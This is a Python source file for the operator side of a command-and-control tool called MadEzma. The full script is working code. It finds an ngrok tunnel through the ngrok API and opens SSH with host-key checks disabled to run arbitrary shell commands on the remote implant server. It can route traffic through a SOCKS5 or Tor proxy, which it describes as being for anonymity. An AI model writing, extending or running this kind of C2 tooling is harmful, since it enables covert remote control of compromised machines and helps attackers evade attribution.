#!/usr/bin/env python3
"""MadEzma C2 - commander (operator side).

Sends commands to a running MadEzma server. By default it resolves the
ngrok tunnel's public host:port through the ngrok official API; use
--host/--port to target the server directly (e.g. local testing).

Supports routing the connection through a SOCKS5 proxy for anonymity.

Usage:
    python3 mcz_commander.py "whoami"
    python3 mcz_commander.py "ls -la" --proxy socks5://127.0.0.1:9050
    python3 mcz_commander.py "whoami" --host 127.0.0.1 --port 8022

Configuration:
    config.json (see template) or environment variables:
        MADZMA_NGROK_API_KEY    ngrok API key for tunnel discovery
"""

import argparse
import asyncio
import json
import os
import sys
from urllib.parse import urlsplit

import asyncssh
import requests
import socks

from madezma.banner import C, color, die, info, print_banner

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DEFAULT_CONFIG = os.path.join(BASE_DIR, "config.json")

NGROK_API_URL = "https://api.ngrok.com/endpoints"


def load_api_key(config_path: str) -> str:
    api_key = os.environ.get("MADZMA_NGROK_API_KEY")
    if api_key:
        return api_key
    if os.path.exists(config_path):
        with open(config_path) as f:
            cfg = json.load(f)
        return cfg.get("ngrok", {}).get("api_key", "")
    return ""


def discover_tunnel(api_key: str, proxy: str | None) -> tuple[str, str]:
    """Query the ngrok API for the active tunnel's public host and port."""
    headers = {"Authorization": f"Bearer {api_key}", "Ngrok-Version": "2"}
    proxies = None
    if proxy:
        proxies = {"http": proxy, "https": proxy}

    response = requests.get(NGROK_API_URL, headers=headers, proxies=proxies)
    if response.status_code != 200:
        die(f"ngrok API error: {response.status_code} - {response.text}")

    data = response.json()
    try:
        endpoint = data["endpoints"][0]
        hostport = endpoint["hostport"]
        host, port = hostport.split(":")
        info(f"Discovered ngrok tunnel: {host}:{port}")
        return host, port
    except (IndexError, KeyError, ValueError):
        die("No active ngrok tunnel found (is the server running?)")


async def run_client(host: str, port: int, command: str, proxy: str | None) -> None:
    asyncssh_kwargs = {
        "known_hosts": None,
        "client_keys": ["id_rsa"],
    }

    if proxy:
        proxy_parts = urlsplit(proxy)
        if proxy_parts.scheme != "socks5":
            die(f"Unsupported proxy scheme '{proxy_parts.scheme}' (use socks5://host:port)")
        sock = socks.socksocket()
        sock.set_proxy(socks.SOCKS5, proxy_parts.hostname, proxy_parts.port or 1080)
        sock.connect((host, port))
        asyncssh_kwargs["sock"] = sock

    async with asyncssh.connect(host, port, **asyncssh_kwargs) as conn:
        result = await conn.run(command, check=True)
        print(color(result.stdout, C.GREEN), end="")


def main() -> None:
    parser = argparse.ArgumentParser(description="MadEzma C2 - send a command to the server")
    parser.add_argument("command", type=str, help="command to execute on the server")
    parser.add_argument("--proxy", type=str, help="SOCKS5 proxy (e.g. socks5://127.0.0.1:9050)")
    parser.add_argument("--host", type=str, help="server host (skips ngrok tunnel discovery)")
    parser.add_argument("--port", type=int, help="server port (skips ngrok tunnel discovery)")
    parser.add_argument("--config", default=DEFAULT_CONFIG, help="path to config.json")
    parser.add_argument("--api-key", type=str, help="ngrok API key (overrides config.json)")
    args = parser.parse_args()

    print_banner()

    host, port = args.host, args.port
    if host is None or port is None:
        api_key = args.api_key or load_api_key(args.config)
        if not api_key or api_key.startswith("INSERT"):
            die("ngrok API key missing (use --api-key, config.json -> ngrok.api_key or MADZMA_NGROK_API_KEY)")
        host, port = discover_tunnel(api_key, args.proxy)

    if not os.path.exists("id_rsa"):
        die("id_rsa private key not found in the current directory (run mcz_keys.py)")

    try:
        asyncio.run(run_client(host, int(port), args.command, args.proxy))
    except (OSError, asyncssh.Error) as exc:
        die("SSH connection failed: " + str(exc))


if __name__ == "__main__":
    main()




